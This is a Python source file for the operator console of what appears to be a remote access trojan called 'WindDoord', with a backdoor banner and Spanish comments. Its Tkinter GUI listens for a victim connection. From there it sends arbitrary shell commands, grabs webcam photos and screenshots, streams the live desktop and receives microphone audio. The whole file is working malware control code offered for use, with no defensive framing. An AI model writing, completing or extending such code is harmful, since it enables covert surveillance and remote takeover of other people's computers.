import socket
import cv2
import numpy as np
import pyaudio
import tkinter as tk
from tkinter import scrolledtext, messagebox
from threading import Thread
from tkinter import scrolledtext
from PIL import Image, ImageTk  # Requiere instalar Pillow: pip install pillow

baner =  """
 __    __ __ __  __ ____   ____     ___     ___   ____  ____  
 ||    || || ||\ || || \\  || \\   // \\   // \\  || \\ || \\ 
 \\ /\ // || ||\\|| ||  )) ||  )) ((   )) ((   )) ||_// ||  ))
  \V/\V/  || || \|| ||_//  ||_//   \\_//   \\_//  || \\ ||_// 
"""

IP = "0.0.0.0"
PORT = 8080
AUDIO_PORT = 8087  # Puerto para recibir audio

class ServerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("WindDoord")
        self.root.geometry("500x500")

         # Cargar imagen de fondo
        self.bg_image = Image.open("./public/pirate.png")  # Usa tu propia imagen
        self.bg_image = self.bg_image.resize((500, 500), Image.Resampling.LANCZOS)
        self.bg_photo = ImageTk.PhotoImage(self.bg_image)

        # Label con la imagen de fondo
        self.bg_label = tk.Label(root, image=self.bg_photo)
        self.bg_label.place(relwidth=1, relheight=1)

        # Simulación de transparencia: Canvas con opacidad baja
        self.canvas = tk.Canvas(root, bg="black", highlightthickness=0, bd=0)
        self.canvas.place(relx=0.5, rely=0.5, anchor="center", width=400, height=300)
        self.canvas.create_rectangle(0, 0, 400, 300, fill="red", stipple="gray25")  # Simula opacidad

        # Frame para los widgets
        self.frame = tk.Frame(root, bg="red")
        self.frame.place(relx=0.5, rely=0.5, anchor="center")


        # Área de texto para mostrar los mensajes
        self.text_area = scrolledtext.ScrolledText(root, width=55, height=15)
        self.text_area.pack(pady=10)

        # Campo de entrada para escribir comandos
        self.command_entry = tk.Entry(root, width=50)
        self.command_entry.pack(pady=5)

        # Botones de control
        self.btn_command = tk.Button(root, text="Ejecutar Comando 🖥", command=self.send_command)
        self.btn_command.pack(fill=tk.X)

        self.btn_photo = tk.Button(root, text="Tomar Foto 📷", command=self.take_photo)
        self.btn_photo.pack(fill=tk.X)

        self.btn_screenshot = tk.Button(root, text="Capturar Pantalla 🖼", command=self.screenshot)
        self.btn_screenshot.pack(fill=tk.X)

        self.btn_live = tk.Button(root, text="Ver Escritorio 🖥", command=self.live_screen)
        self.btn_live.pack(fill=tk.X)

        self.btn_audio = tk.Button(root, text="Escuchar Audio 🎙️", command=self.start_audio_server)
        self.btn_audio.pack(fill=tk.X)

        self.btn_exit = tk.Button(root, text="Salir ❌", command=self.exit_server)
        self.btn_exit.pack(fill=tk.X)

        # Iniciar automáticamente el servidor y el audio
        self.server_thread = Thread(target=self.start_server, daemon=True)
        self.server_thread.start()

        self.audio_thread = Thread(target=self.receive_audio, daemon=True)
        self.audio_thread.start()
        
    def toggle_audio(self):
        """ Inicia o detiene el audio """
        if self.audio_active:
            self.conn.send(b"stop_audio")  # Enviar comando al cliente
            self.audio_active = False
            self.btn_audio.config(text="Iniciar Audio 🎙️")
            self.log("[✔] Transmisión de audio detenida")
        else:
            self.conn.send(b"start_audio")  # Enviar comando al cliente
            self.audio_active = True
            self.btn_audio.config(text="Detener Audio ❌")
            self.log("[✔] Transmisión de audio iniciada")

    def log(self, message):
        """ Muestra mensajes en la interfaz """
        self.text_area.insert(tk.END, message + "\n")
        self.text_area.yview(tk.END)

    def log(self, message):
        self.text_area.insert(tk.END, message + "\n")
        self.text_area.yview(tk.END)

    def start_server(self):
        self.s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.s.bind((IP, PORT))
        self.s.listen(1)
        self.log(f"{baner}")
        self.log(f"[*] Esperando conexión en {IP}:{PORT}...")

        self.conn, addr = self.s.accept()
        self.log(f"[+] Conexión establecida con {addr[0]}:{addr[1]}")

    def send_command(self):
        command = self.command_entry.get()
        if command:
            try:
                self.conn.send(command.encode())
                response = self.conn.recv(4096).decode("utf-8")
                self.text_area.insert(tk.END, f"\nSalida del comando:\n{response}\n")
                self.text_area.see(tk.END)
            except Exception as e:
                messagebox.showerror("Error", f"Fallo al enviar comando: {e}")
        else:
            messagebox.showwarning("Advertencia", "El campo de comando está vacío")

    def receive_audio(self):
        CHUNK = 1024
        FORMAT = pyaudio.paInt16
        CHANNELS = 1
        RATE = 44100

        p = pyaudio.PyAudio()
        stream = p.open(format=FORMAT, channels=CHANNELS,
                        rate=RATE, output=True,
                        frames_per_buffer=CHUNK)

        audio_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        audio_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        audio_socket.bind(("0.0.0.0", AUDIO_PORT))
        audio_socket.listen(1)
        self.log(f"[+] Servidor de audio escuchando en el puerto {AUDIO_PORT}...")

        conn, addr = audio_socket.accept()
        self.log(f"[+] Conexión de audio establecida con {addr}")

        try:
            while True:
                data = conn.recv(CHUNK)
                if not data:
                    break
                stream.write(data)
        except Exception as e:
            self.log(f"[!] Error en el servidor de audio: {e}")

        stream.stop_stream()
        stream.close()
        p.terminate()
        conn.close()
        audio_socket.close()

    def start_audio_server(self):
        Thread(target=self.receive_audio, daemon=True).start()

    def take_photo(self):
        self.conn.send(b"take_photo")
        self.receive_file("photo.jpg")
        self.log("[✔] Foto recibida: photo.jpg")

    def screenshot(self):
        self.conn.send(b"screenshot")
        self.receive_file("screenshot.jpg")
        self.log("[✔] Captura de pantalla recibida: screenshot.jpg")

    def receive_file(self, filename):
        data = b""
        while True:
            packet = self.conn.recv(4096)
            if b"<END>" in packet:
                data += packet.replace(b"<END>", b"")
                break
            data += packet
        with open(filename, "wb") as file:
            file.write(data)

    def live_screen(self):
        self.conn.send(b"live_screen")
        self.receive_screenshot()

    def receive_screenshot(self):
        data = b""
        while True:
            packet = self.conn.recv(4096)
            if not packet:
                break
            data += packet
            if b"<END>" in data:
                data = data.replace(b"<END>", b"")
                img_np = np.frombuffer(data, dtype=np.uint8)
                img = cv2.imdecode(img_np, cv2.IMREAD_COLOR)
                if img is not None:
                    cv2.imshow("Pantalla en tiempo real", img)
                    cv2.waitKey(1)
                data = b""

    def exit_server(self):
        self.conn.send(b"exit")
        self.conn.close()
        self.s.close()
        self.root.quit()

if __name__ == "__main__":
    root = tk.Tk()
    app = ServerApp(root)
    root.mainloop()
